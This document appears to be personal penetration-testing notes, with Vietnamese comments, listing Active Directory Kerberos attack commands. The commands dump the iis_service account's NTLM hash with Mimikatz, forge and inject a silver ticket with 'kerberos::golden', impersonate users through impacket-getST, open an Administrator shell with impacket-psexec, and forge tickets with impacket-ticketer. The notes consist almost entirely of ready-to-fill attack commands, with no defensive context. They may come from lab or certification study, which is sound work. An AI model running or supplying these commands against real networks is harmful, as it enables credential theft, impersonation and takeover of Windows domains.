- [ ] `whoami /user`  
    `bỏ phần RID cuối cùng`
- [ ] `mimikataz`  
    `lấy NTLM hash của iis_service`
- [ ] `kerberos::golden /sid:<DOMAIN_SID> /domain:<DOMAIN_NAME> /target:<TARGET_FQDN> /service:<SERVICE_TYPE> /rc4:<SPN_NTLM_HASH> /user:<USERNAME> /ptt`
- [ ] `exit`
- [ ] `klist`
- [ ] `(iwr -UseDefaultCredentials http://web04).Content`


- Method - 2
	- [ ] `impacket-getST -spn <SPN_MỤC_TIÊU> -impersonate <USER_CẦN_GIẢ_MẠO> -hashes :<NTLM_HASH> <DOMAIN>/<TÀI_KHOẢN_BỊ_CHIẾM>`
	- [ ] `export KRB5CCNAME=Administrator.ccache`
	- [ ] `impacket-psexec -k -no-pass <DOMAIN>/Administrator@<TÊN_MÁY_CHỦ_MỤC_TIÊU>`
		![[Screenshot 2026-11-25 at 14.45.22.png]]
- Case - 2
	- [ ] `impacket-ticketer -spn <Target-SPN> -domain-sid <Doamain-Sid> -group <Target-SPN> -nthash <ntlm-hash> Administrator`
		![[Screenshot 2026-12-08 at 10.45.44.png]]![[Screenshot 2026-12-08 at 10.49.17.png]]